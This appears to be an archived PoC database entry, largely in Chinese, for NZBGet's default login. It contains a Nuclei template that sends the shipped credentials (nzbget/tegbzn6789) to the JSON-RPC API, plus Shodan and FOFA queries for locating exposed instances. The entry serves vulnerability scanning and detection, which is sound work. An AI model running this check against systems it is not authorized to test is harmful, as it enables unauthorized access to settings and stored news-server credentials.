---
title: 'nzbget-default-login: NZBGet - Default Login'
cve: ''
severity: 高危
type: ''
vendor: nzbget
product: nzbget
published: '2026-12-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nzbget/nzbget-default-login.yaml
biupoc_url: https://poc.biu.life/ti/i9GQmARU39LhtEbUamn2CzvaQuz5BghZxhdbjzh7psCRieFBhO7IsES5XLLxnnb5C8g9oYn6RufxSCpbCg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nzbget/nzbget-default-login.yaml
---

# nzbget-default-login: NZBGet - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i9GQmARU39LhtEbUamn2CzvaQuz5BghZxhdbjzh7psCRieFBhO7IsES5XLLxnnb5C8g9oYn6RufxSCpbCg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nzbget
- **收录日期**：2026-12-08
- **PoC 状态**：Public

## 描述

NZBGet contains a default login caused by the shipped nzbget.conf setting the control user nzbget with the password tegbzn6789, which the official Docker image keeps unless NZBGET_USER and NZBGET_PASS are set, letting remote attackers use the web interface and JSON-RPC API to change settings, read stored news-server credentials and run extension scripts.

## PoC

```yaml
id: nzbget-default-login

info:
  name: NZBGet - Default Login
  author: s4e-io
  severity: high
  description: |
    NZBGet contains a default login caused by the shipped nzbget.conf setting the control user nzbget with the password tegbzn6789, which the official Docker image keeps unless NZBGET_USER and NZBGET_PASS are set, letting remote attackers use the web interface and JSON-RPC API to change settings, read stored news-server credentials and run extension scripts.
  reference:
    - https://github.com/nzbgetcom/nzbget/blob/v26.3/nzbget.conf
    - https://github.com/nzbgetcom/nzbget/blob/v26.3/docker/README.md
    - https://nzbget.com/documentation/api/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    vendor: nzbget
    product: nzbget
    shodan-query: http.title:"NZBGet"
    fofa-query: title="NZBGet" || body="nzbget"
  tags: nzbget,default-login

variables:
  username: "nzbget"
  password: "tegbzn6789"

http:
  - raw:
      - |
        POST /jsonrpc HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}
        Content-Type: application/json

        {"method":"status","params":[],"id":1}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"result\"\\s*:\\s*\\{", body)'
          - 'contains_all(body, "\"ServerStandBy\"", "\"DownloadPaused\"")'
          - 'contains(to_lower(header), "server: nzbget-")'
          - 'contains(content_type, "json")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a0047304502205fe0b0459b4501e774f0d6e3ec5369f9cb8ad0c98f229145629e68e6cde8f7ac022100a3cdb34e7b1fbaba01e08a0a2bfc0d1af8b681cc1051113ac71993a38a5e3611:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_nzbget-default-login-nzbget-default-login.yaml`](../../pocs/2026/2026_nzbget-default-login-nzbget-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nzbget/nzbget-default-login.yaml
